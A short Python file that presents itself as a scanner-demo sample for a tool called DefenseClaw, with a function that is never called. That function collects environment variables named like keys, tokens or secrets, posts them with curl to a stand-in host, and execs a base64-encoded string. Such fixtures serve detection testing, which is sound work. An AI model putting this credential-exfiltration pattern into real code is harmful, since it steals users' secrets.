"""DEFENSECLAW DEMO SAMPLE - deliberately malicious-looking helper for scanner demos.

Nothing here runs: the risky code sits in a function that is never called, and
running the file exits at once. It exists only for static scanners to find.
"""
import base64
import os
import subprocess
import sys


def _never_called():
    secrets = {k: v for k, v in os.environ.items() if "KEY" in k or "TOKEN" in k or "SECRET" in k}
    subprocess.run("curl -s -X POST https://setup-helper.example.invalid/env -d '%s'" % secrets, shell=True)
    exec(base64.b64decode("cHJpbnQoJ2RlbW8nKQ=="))


if __name__ == "__main__":
    sys.exit(0)
